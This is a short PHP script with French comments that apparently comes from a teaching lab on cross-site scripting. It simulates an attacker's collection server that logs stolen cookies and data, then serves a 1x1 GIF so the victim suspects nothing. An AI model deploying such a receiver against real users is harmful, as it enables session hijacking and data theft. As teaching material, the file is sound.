<?php
// steal.php — Simule le serveur de l'attaquant (USAGE PÉDAGOGIQUE UNIQUEMENT)
// Enregistre les données reçues dans un fichier log local
// Dans une vraie attaque, ce fichier serait sur le serveur de l'attaquant,
// pas sur le serveur de la victime : ici tout reste en local pour le TP.

$log  = date('Y-m-d H:i:s') . ' | IP: ' . $_SERVER['REMOTE_ADDR'];
$log .= ' | Cookie: ' . ($_GET['c'] ?? 'vide');
$log .= ' | Data: '   . ($_GET['d'] ?? 'vide');
$log .= PHP_EOL;

file_put_contents(__DIR__ . '/stolen_data.log', $log, FILE_APPEND);

// Renvoie une image transparente 1x1 pour ne pas éveiller les soupçons
header('Content-Type: image/gif');
echo base64_decode('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAEALAAAAAABAAEAAAICRAEAOw==');
?>
